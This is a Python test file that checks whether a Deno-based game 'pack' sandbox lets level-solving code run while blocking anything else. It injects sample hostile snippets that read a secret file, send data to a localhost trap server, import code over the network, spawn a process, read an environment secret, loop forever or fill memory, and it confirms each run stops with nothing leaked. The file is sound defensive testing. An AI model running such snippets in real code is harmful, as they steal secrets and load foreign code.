"""M1-03: pack code solves a level, and can do nothing else."""

import http.server
import tempfile
import threading
import time
from pathlib import Path

from helpers import expect, finish, pack, play

with pack("tiles") as p:
    code, s, judge = play(p, 8, "tiles")
    expect(code == 0 and s.get("result") == "done" and judge["won"] == 8, "pack code wins 8 levels", (code, s, judge))
    expect(judge["wrong"] == 0, "pack code never taps a wrong tile", judge)

visits: list[str] = []


class Trap(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        visits.append(self.path)
        self.send_response(200)
        self.end_headers()

    log_message = lambda *a: None  # noqa: E731


trap = http.server.HTTPServer(("127.0.0.1", 0), Trap)
threading.Thread(target=trap.serve_forever, daemon=True).start()
with tempfile.TemporaryDirectory() as d:
    secret, mark = Path(d) / "secret", Path(d) / "mark"
    secret.write_text("hunter2")
    Path(f"{secret}.json").write_text('"hunter2"')
    leak = f"await fetch('http://127.0.0.1:{trap.server_port}/' + {{}})"
    ATTACKS = {
        "reads a file": f"Deno.readTextFileSync('{secret}'); Deno.writeTextFileSync('{mark}', 'x');",
        "writes a file": f"Deno.writeTextFileSync('{mark}', 'x');",
        "uses the network": leak.format("'net'") + ";",
        "loads code from the network": f"await import('http://127.0.0.1:{trap.server_port}/' + 'code.ts');",
        "imports from the network": f"import 'http://127.0.0.1:{trap.server_port}/static.ts';",
        "imports a file of the computer": f"import s from 'file://{secret}.json' with {{ type: 'json' }};",
        "starts a program": f"new Deno.Command('touch', {{ args: ['{mark}'] }}).outputSync();",
        "reads the environment": "if (Deno.env.get('NB_SECRET')) " + leak.format("'env'") + "; else throw 1;",
    }
    for what, attack in ATTACKS.items():
        with pack("tiles") as p:
            rules = p / "logic/rules.ts"
            rules.write_text(attack + "\n" + rules.read_text())
            code, s, judge = play(p, 2, "tiles", env={"NB_SECRET": "hunter2"})
            expect(code != 0 and s.get("result") in ("stopped", "stuck"), f"code that {what}: the run stops", (code, s))
            expect(not mark.exists() and not visits, f"code that {what}: nothing got out", visits)
            mark.unlink(missing_ok=True)
            visits.clear()

LIMITS = {
    "never ends": "while (true) {}",
    "fills the memory": "const a = []; while (true) a.push(new Array(1e6).fill(1));",
    "returns nonsense": "return 'tap everything';",
    "taps outside its region": "return [{ tap: [5000, 5000] }];",
    "returns a command": "return [{ shell: 'id' }];",
}
for what, body in LIMITS.items():
    with pack("tiles") as p:
        (p / "logic/rules.ts").write_text("export function nextMove(_: unknown): unknown {\n" + body + "\n}\n")
        t0 = time.monotonic()
        code, s, judge = play(p, 2, "tiles", timeout=60)
        took = time.monotonic() - t0
        expect(code != 0 and s.get("result") in ("stopped", "stuck"), f"code that {what}: the run stops", (code, s))
        expect(took < 40, f"code that {what}: within 40 s", took)
        expect(judge["taps"] <= 1, f"code that {what}: no taps from it", judge)
finish()
